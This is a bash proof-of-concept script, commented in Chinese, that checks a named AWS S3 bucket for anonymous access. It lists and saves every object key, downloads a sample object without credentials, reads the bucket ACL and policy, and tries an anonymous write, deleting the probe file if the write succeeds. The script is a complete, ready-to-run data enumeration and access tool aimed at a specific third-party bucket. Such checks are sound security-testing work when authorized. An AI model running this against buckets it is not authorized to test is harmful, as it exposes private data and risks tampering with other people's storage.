#!/usr/bin/env bash
# S3 桶匿名可列举 + 匿名下载 PoC（存在性判定 + 全量 Key 落盘 + 单对象验证 + 阴性对照）
# 用法：BUCKET=team-pulse REGION=ap-south-1 bash s3_bucket_anon_list_download.sh
set -u
BUCKET="${BUCKET:?need BUCKET}"
REGION="${REGION:-ap-south-1}"
BASE="https://${BUCKET}.s3.${REGION}.amazonaws.com"
OUT="${OUT:-tp_keys.json}"
PROBE="write-probe-$RANDOM$RANDOM.txt"
CURL="curl -sk --noproxy '*' --max-time 25"

# ---------- [0] 桶是否存在且属该区（跨区会返回 PermanentRedirect + x-amz-bucket-region）----------
$CURL -D- -o /dev/null "$BASE/?list-type=2&max-keys=1" | sed -n '1p;/x-amz-bucket-region/Ip'

# ---------- [1] 列举存在性判定：必须看到 ListBucketResult ----------
R=$($CURL "$BASE/?list-type=2&max-keys=5")
echo "$R" | grep -q '<ListBucketResult>' || { echo "[X] 不可匿名列举（回落 HTML 或 Error）"; echo "$R" | head -c 300; exit 1; }
echo "[+] 匿名可列举，示例："
echo "$R" | grep -o '<Key>[^<]*</Key>' | sed 's/<[^>]*>//g'
echo "$R" | grep -o '<NextContinuationToken>[^<]*' | sed 's/.*>//' > .tok0

# ---------- [2] 全量翻页（每条 ≤1000，按 token 循环至 IsTruncated=false）----------
: > "$OUT.keys"; TOKEN=""; PAGES=0
while :; do
  Q="?list-type=2&max-keys=1000"
  [ -n "$TOKEN" ] && Q="$Q&continuation-token=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$TOKEN")"
  PAGE=$($CURL "$BASE/$Q") || break
  echo "$PAGE" | grep -o '<Key>[^<]*</Key>' | sed 's/<[^>]*>//g' >> "$OUT.keys"
  PAGES=$((PAGES+1))
  [ $((PAGES % 10)) -eq 0 ] && echo "  ... 已翻 $PAGES 页，累计 $(wc -l < "$OUT.keys") 个 Key"
  echo "$PAGE" | grep -q '<IsTruncated>true' || break
  TOKEN=$(echo "$PAGE" | grep -o '<NextContinuationToken>[^<]*' | sed 's/.*>//')
  [ -z "$TOKEN" ] && break
  sleep 0.3
done
TOTAL=$(wc -l < "$OUT.keys"); [ "$TOTAL" -eq 0 ] && { echo "[X] 无 Key"; exit 1; }
# 扩展名分布 + 体积合计（体积需再发 HEAD，量大时可只统计分布）
echo "[+] 共 $TOTAL 个 Key；扩展名分布："
sed 's/.*\.//' "$OUT.keys" | sort | uniq -c | sort -rn | head -20
cp "$OUT.keys" "$OUT"

# ---------- [3] 匿名取对象（关键：不带任何 X-Amz-* 签名参数）----------
KEY=$(grep -m1 -E '\.(pdf|jpg|jpeg|png|mp4)$' "$OUT") || KEY=$(head -1 "$OUT")
echo "[+] 匿名 GET $KEY"
$CURL -D- -o "sample.bin" "$BASE/$KEY" | sed -n '1p;/content-type/Ip;/content-length/Ip'
file "sample.bin"; head -c 8 "sample.bin" | xxd | head -1

# ---------- [4] ACL 匿名可读（印证是桶级 AllUsers READ，而非个别对象）----------
echo "--- GET /?acl ---"; $CURL -o acl.xml -w '%{http_code}\n' "$BASE/?acl"; grep -o '<ID>[^<]*' acl.xml | head -2

# ---------- [5] 阴性对照：policy 与写权限 ----------
echo "--- GET /?policy ---"; $CURL -o /dev/null -w '%{http_code}\n' "$BASE/?policy"
PC=$($CURL -o /dev/null -w '%{http_code}' -X PUT -H 'Content-Type: text/plain' --data 'ANON-WRITE-PROBE' "$BASE/$PROBE")
echo "--- PUT $PROBE -> $PC ---"
if [ "$PC" = 200 ] || [ "$PC" = 204 ]; then
  echo "[!] 桶可写，回滚："; $CURL -o /dev/null -w '%{http_code}\n' -X DELETE "$BASE/$PROBE"
else
  echo "[-] 只读（预期 403 AccessDenied）"
fi